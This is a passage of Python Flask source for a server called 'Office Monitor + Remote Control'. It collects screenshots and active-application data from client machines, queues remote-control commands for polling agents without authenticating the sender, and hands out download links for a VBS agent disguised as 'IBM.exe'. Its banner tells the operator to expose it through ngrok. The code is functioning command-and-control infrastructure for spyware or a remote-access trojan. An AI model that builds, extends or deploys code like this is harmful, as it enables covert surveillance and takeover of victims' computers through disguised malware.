    d  = request.get_json(force=True, silent=True) or {}
    n  = d.get("pc_name","unknown")
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    ss = d.get("screenshot","")
    if ss:
        try:
            fname = f"{n}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
            with open(os.path.join(SCREENSHOT_DIR, fname),"wb") as f:
                f.write(base64.b64decode(ss))
        except: pass
    clients[n] = {
        "pc_name":n, "active_app":d.get("active_app","Unknown"),
        "screenshot_b64":ss, "last_seen":ts,
        "os":d.get("os","Unknown"), "online":True,
    }
    return jsonify({"status":"ok"}), 200

@app.route("/api/live")
def api_live():
    result=[]
    for n,i in clients.items():
        i["online"]=is_online(i["last_seen"])
        result.append({"pc_name":n,"screenshot_b64":i.get("screenshot_b64",""),
            "active_app":i.get("active_app",""),"last_seen":i.get("last_seen",""),
            "online":i["online"],"os":i.get("os","")})
    return jsonify(result)

@app.route("/api/rc", methods=["POST"])
def api_rc_send():
    d  = request.get_json(force=True, silent=True) or {}
    pc = d.get("pc_name")
    if not pc: return jsonify({"error":"no pc_name"}), 400
    cmd = {k:v for k,v in d.items() if k!="pc_name"}
    q   = get_rc_queue(pc)
    try: q.put_nowait(cmd)
    except queue.Full: pass
    return jsonify({"ok":True})

@app.route("/api/rc/poll")
def api_rc_poll():
    if request.headers.get("Authorization","") != f"Bearer {API_TOKEN}":
        return jsonify({"error":"Unauthorized"}), 401
    pc   = request.args.get("pc","")
    q    = get_rc_queue(pc)
    cmds = []
    try:
        while True: cmds.append(q.get_nowait())
    except queue.Empty: pass
    return jsonify(cmds)

@app.route("/generate_link")
def generate_link():
    token = secrets.token_urlsafe(16)
    download_links[token] = {"created_at":datetime.now().isoformat(),"uses":0}
    return redirect("/dashboard")

@app.route("/download/<token>/agent.vbs")
def dl_vbs(token):
    if token not in download_links: abort(404)
    download_links[token]["uses"] += 1
    buf = BytesIO(make_vbs(get_base_url()).encode("utf-8")); buf.seek(0)
    return send_file(buf, as_attachment=True,
                     download_name="IBM.exe",
                     mimetype="application/octet-stream")

@app.route("/dashboard")
def dashboard():
    cv = {}
    for n,i in clients.items():
        i["online"]=is_online(i["last_seen"]); cv[n]=i
    sdata = {n:i["screenshot_b64"] for n,i in cv.items() if i.get("screenshot_b64")}
    links = None
    if download_links:
        tok  = list(download_links.keys())[-1]
        base = get_base_url()
        links = {"vbs": f"{base}/download/{tok}/agent.vbs"}
    return render_template_string(DASHBOARD_HTML,
        clients=cv, total=len(cv),
        online=sum(1 for c in cv.values() if c["online"]),
        offline=sum(1 for c in cv.values() if not c["online"]),
        links=links, sdata=sdata)

@app.route("/")
def index(): return redirect("/dashboard")

if __name__=="__main__":
    print("""
╔══════════════════════════════════════════════╗
║  OFFICE MONITOR + REMOTE CONTROL            ║
║  pip install flask pyautogui Pillow         ║
║  python main.py                             ║
║  ngrok http 5000  (other terminal)          ║
╚══════════════════════════════════════════════╝
""")
    app.run(host="0.0.0.0", port=SERVER_PORT, debug=False, threaded=True)
